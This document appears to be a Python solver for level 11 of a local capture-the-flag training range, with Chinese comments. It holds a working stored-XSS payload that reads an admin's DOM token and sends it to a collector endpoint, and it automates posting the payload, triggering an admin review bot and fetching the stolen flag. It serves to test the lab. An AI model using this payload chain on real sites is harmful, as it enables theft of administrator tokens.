"""l11 预期解法：投递一条适配迷你浏览器语法的 payload → 触发审核机器人 → 回收端点取回。

真实链路：真的 POST 留言、真的让机器人以管理员身份打开控制台、
payload 里读的是 DOM 上的令牌（不是 cookie —— cookie 是 HttpOnly）。
"""
from __future__ import annotations

import json
import re
import urllib.error
import urllib.request

# 兼容 minijs 规格：内联事件属性 + new Image() + dataset 读取 + 字符串拼接
# （没有 Promise/箭头函数/模板字符串 —— 规格里写明不支持）
PAYLOAD = (
    '<img src=x onerror="new Image().src=\'/collect?d=\'+'
    'document.getElementById(\'ops-token\').dataset.token">'
)


def _port(svcs) -> int:
    return next(s["port"] for s in svcs if s["name"] == "web")


def _http(method: str, url: str, data=None, headers=None, timeout: float = 20.0):
    body = None
    h = {"User-Agent": "range-selftest/1.0"}
    if data is not None:
        body = json.dumps(data).encode() if isinstance(data, (dict, list)) else str(data).encode()
        h["Content-Type"] = "application/json"
    h.update(headers or {})
    req = urllib.request.Request(url, data=body, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def _json(method, url, data=None, headers=None):
    status, text = _http(method, url, data, headers)
    try:
        return status, json.loads(text)
    except Exception:
        return status, {"_raw": text[:400]}


def solve(level, ctx, svcs):
    base = f"http://127.0.0.1:{_port(svcs)}"

    # 1) 先看反馈页（确认渲染方式与响应头）
    status, page = _http("GET", f"{base}/feedback")
    if status != 200:
        raise RuntimeError(f"反馈页不可用 {status}")

    # 2) 投递留言
    status, res = _json("POST", f"{base}/feedback", {"comment": PAYLOAD})
    if status != 200 or not res.get("ok"):
        raise RuntimeError(f"留言失败 {status} {res}")

    # 3) 触发审核机器人（它默认打开管理员控制台）
    status, bot = _json("GET", f"{base}/bot/visit?url=/admin")
    if status != 200:
        raise RuntimeError(f"机器人触发失败 {status} {bot}")
    if not bot.get("scripts_executed"):
        raise RuntimeError(f"机器人没有执行任何脚本：{bot}")

    # 4) 回收端点取回
    status, got = _json("GET", f"{base}/collect")
    if status != 200:
        raise RuntimeError(f"回收端不可用 {status}")
    blob = json.dumps(got, ensure_ascii=False)
    m = re.search(r"DSEC\{l11-[0-9a-f]+\}", blob)
    if not m:
        raise RuntimeError(f"回收端没有拿到令牌：{blob[:300]}")
    return m.group(0)
